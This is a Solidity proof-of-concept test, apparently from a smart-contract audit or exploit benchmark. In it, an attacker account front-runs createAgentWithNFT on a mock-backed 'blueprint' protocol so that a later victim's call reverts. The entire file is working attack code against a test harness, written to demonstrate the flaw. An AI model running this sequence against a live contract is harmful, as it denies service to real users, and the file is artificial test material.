// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L00_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker;
    address victim1;
    address victim2;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        attacker = address(0xA11CE);
        victim1 = address(0xB0B1);
        victim2 = address(0xB0B2);
        nft.mint(attacker, 1);
        nft.mint(victim1, 2);
        nft.mint(victim2, 513);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _setup();
        _attacker(attacker);
        _victim(victim1);
        _victim(victim2);
        _protocol(address(blueprint));

        bytes4 sel = bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)"));
        bytes32 pA = keccak256("projA");
        bytes32 pB = keccak256("projB");
        bytes32 pC = keccak256("projC");

        bytes memory dataBefore = abi.encodeWithSelector(sel, pA, "proposal", address(0), "url", 2);
        vm.prank(victim1);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.createAgentWithNFT(pB, "proposal", address(0), "url", 1);

        bytes memory dataAfter = abi.encodeWithSelector(sel, pC, "proposal", address(0), "url", 513);
        vm.prank(victim2);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");
    }
}
